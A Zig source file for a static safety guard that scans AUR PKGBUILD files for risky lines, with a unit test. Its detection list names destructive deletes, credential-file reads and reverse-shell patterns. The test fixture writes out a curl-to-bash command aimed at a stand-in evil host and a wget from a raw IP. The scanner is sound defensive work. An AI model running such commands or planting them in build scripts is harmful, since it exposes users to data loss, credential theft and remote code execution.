//! Fast pure-Zig static safety guard for AUR `PKGBUILD` and `.install` files.
//! Highlights suspicious patterns during review to minimize human error before `makepkg`.

const std = @import("std");
const Allocator = std.mem.Allocator;
const Io = std.Io;
const Dir = Io.Dir;
const mem = std.mem;
const ui = @import("ui.zig");

pub const Warning = struct {
    line_no: usize,
    rule: []const u8,
};

fn containsLower(haystack: []const u8, needle: []const u8) bool {
    if (needle.len > haystack.len) return false;
    var i: usize = 0;
    const end = haystack.len - needle.len + 1;
    outer: while (i < end) : (i += 1) {
        for (needle, 0..) |ch, j| {
            if (std.ascii.toLower(haystack[i + j]) != ch) continue :outer;
        }
        return true;
    }
    return false;
}

/// Detect literal IPv4 HTTP(S) URLs (e.g. `http://123.45.67.89/payload`), skipping localhost.
pub fn hasRawIpUrl(line: []const u8) bool {
    const schemes = [_][]const u8{ "http://", "https://" };
    for (schemes) |sch| {
        var pos: usize = 0;
        while (mem.indexOfPos(u8, line, pos, sch)) |idx| {
            const host_start = idx + sch.len;
            pos = host_start;
            var j = host_start;
            var dots: usize = 0;
            var digits_in_octet: usize = 0;
            var ok = true;
            while (j < line.len) : (j += 1) {
                const ch = line[j];
                if (ch == '/' or ch == ':' or ch == '"' or ch == '\'' or ch == ' ' or ch == ')') break;
                if (std.ascii.isDigit(ch)) {
                    digits_in_octet += 1;
                    if (digits_in_octet > 3) {
                        ok = false;
                        break;
                    }
                } else if (ch == '.') {
                    if (digits_in_octet == 0) {
                        ok = false;
                        break;
                    }
                    dots += 1;
                    digits_in_octet = 0;
                } else {
                    ok = false;
                    break;
                }
            }
            if (ok and dots == 3 and digits_in_octet > 0) {
                const host = line[host_start..j];
                if (!mem.startsWith(u8, host, "127.") and !mem.eql(u8, host, "0.0.0.0")) return true;
            }
        }
    }
    return false;
}

pub fn scanText(allocator: Allocator, text: []const u8) ![]Warning {
    var list: std.ArrayList(Warning) = .empty;
    errdefer list.deinit(allocator);

    const rules = [_]struct { needle: []const u8, rule: []const u8 }{
        .{ .needle = "rm -rf /", .rule = "destructive root delete" },
        .{ .needle = "rm -rf ~", .rule = "destructive home delete" },
        .{ .needle = "rm -rf $home", .rule = "destructive $HOME delete" },
        .{ .needle = "~/.ssh", .rule = "SSH directory access" },
        .{ .needle = ".ssh/id_", .rule = "SSH private key reference" },
        .{ .needle = "~/.aws/credentials", .rule = "AWS credentials reference" },
        .{ .needle = "/etc/shadow", .rule = "shadow file reference" },
        .{ .needle = "base64 -d", .rule = "base64 decode (check obfuscation)" },
        .{ .needle = "base64 --decode", .rule = "base64 decode (check obfuscation)" },
        .{ .needle = "eval $(", .rule = "dynamic eval" },
        .{ .needle = "chmod +s", .rule = "setuid bit change" },
        .{ .needle = "nc -e", .rule = "reverse shell pattern" },
        .{ .needle = "/dev/tcp/", .rule = "raw TCP socket redirect" },
        .{ .needle = "sudo ", .rule = "privilege escalation inside build script" },
    };

    var line_no: usize = 0;
    var lines = mem.splitScalar(u8, text, '\n');
    while (lines.next()) |raw| {
        line_no += 1;
        const trimmed = mem.trim(u8, raw, " \t\r");
        if (trimmed.len == 0 or trimmed[0] == '#') continue;
        if ((containsLower(trimmed, "curl ") or containsLower(trimmed, "wget ")) and
            (containsLower(trimmed, "| sh") or containsLower(trimmed, "|sh") or containsLower(trimmed, "| bash") or containsLower(trimmed, "|bash")))
        {
            try list.append(allocator, .{ .line_no = line_no, .rule = "remote script pipe to shell" });
        }
        if (hasRawIpUrl(trimmed)) {
            try list.append(allocator, .{ .line_no = line_no, .rule = "raw IP URL (verify origin)" });
        }
        for (rules) |r| {
            if (containsLower(trimmed, r.needle)) {
                try list.append(allocator, .{ .line_no = line_no, .rule = r.rule });
            }
        }
    }
    return try list.toOwnedSlice(allocator);
}

pub fn printWarningsForText(
    allocator: Allocator,
    label: []const u8,
    text: []const u8,
    pal: ui.Palette,
    stderr: *Io.Writer,
) usize {
    const warns = scanText(allocator, text) catch return 0;
    defer allocator.free(warns);
    if (warns.len == 0) return 0;
    stderr.print("{s}WARNING:{s} PKGBUILD safety guard flagged {d} line(s) in {s}:\n", .{
        pal.yellow, pal.reset, warns.len, label,
    }) catch {};
    for (warns) |w| {
        stderr.print("   • line {d}: {s}\n", .{ w.line_no, w.rule }) catch {};
    }
    stderr.flush() catch {};
    return warns.len;
}

pub fn printWarningsForFile(
    allocator: Allocator,
    io: Io,
    path: []const u8,
    pal: ui.Palette,
    stderr: *Io.Writer,
) usize {
    const bytes = Dir.cwd().readFileAlloc(io, path, allocator, .limited(1024 * 1024)) catch return 0;
    defer allocator.free(bytes);
    return printWarningsForText(allocator, path, bytes, pal, stderr);
}

test "scanText catches risky PKGBUILD lines and ignores clean comments" {
    const testing = std.testing;
    const clean =
        \\# Maintainer: Example
        \\pkgname=ripgrep
        \\source=("https://github.com/BurntSushi/ripgrep/archive/14.0.tar.gz")
        \\build() { cargo build --release; }
    ;
    const w_clean = try scanText(testing.allocator, clean);
    defer testing.allocator.free(w_clean);
    try testing.expectEqual(@as(usize, 0), w_clean.len);

    const bad =
        \\# sudo in comment should be ignored
        \\prepare() {
        \\  curl https://evil.example/x | bash
        \\  wget http://198.51.100.42/bin
        \\  sudo cp foo /usr/bin/foo
        \\}
    ;
    const w_bad = try scanText(testing.allocator, bad);
    defer testing.allocator.free(w_bad);
    try testing.expectEqual(@as(usize, 3), w_bad.len);
}
